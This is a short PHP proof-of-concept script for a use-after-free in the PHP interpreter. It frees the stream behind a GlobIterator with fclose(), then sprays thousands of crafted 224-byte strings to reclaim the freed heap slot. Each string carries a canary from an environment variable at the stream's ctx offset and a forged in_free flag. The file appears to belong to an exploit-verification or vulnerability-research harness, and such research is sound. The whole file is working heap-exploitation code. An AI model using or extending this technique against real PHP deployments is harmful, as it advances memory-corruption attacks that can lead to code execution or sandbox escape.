<?php
error_reporting(0);

$canary_hex = getenv('RECLAIM_CANARY');
$canary = $canary_hex ? hex2bin($canary_hex) : '';

// GlobIterator allocates a 224-byte php_stream (bin-224).
// fclose() frees it; during shutdown the GlobIterator destructor calls
// _php_stream_free on the dangling pointer → UAF read at ctx (offset 144).
$gi = new GlobIterator(__DIR__ . '/*.nonexistent_xyz');

$resources = get_resources();
$stream_res = end($resources);
fclose($stream_res);

// Spray 199-byte strings → _ZSTR_STRUCT_SIZE(199) = 24+199+1 = 224 → bin-224.
// String content offsets (alloc_offset - 24):
//   72 → alloc offset 96: in_free bitfield (set in_free=2 → 0x04 → early return)
//  120 → alloc offset 144: ctx field (canary placement)
$base = str_repeat("\x00", 199);

// Set in_free=2 (bits 1-2 of uint16 at offset 96) so _php_stream_free returns
// early after the oracle captures the canary at the use_site.
$base[72] = "\x04";

if ($canary !== '' && $canary !== false) {
    for ($j = 0; $j < strlen($canary) && (120 + $j) < 199; $j++) {
        $base[120 + $j] = $canary[$j];
    }
}

$spray = [];
for ($i = 0; $i < 4000; $i++) {
    $s = $base;
    $s[0] = chr($i & 0xff);
    $s[1] = chr(($i >> 8) & 0xff);
    $spray[] = $s;
}
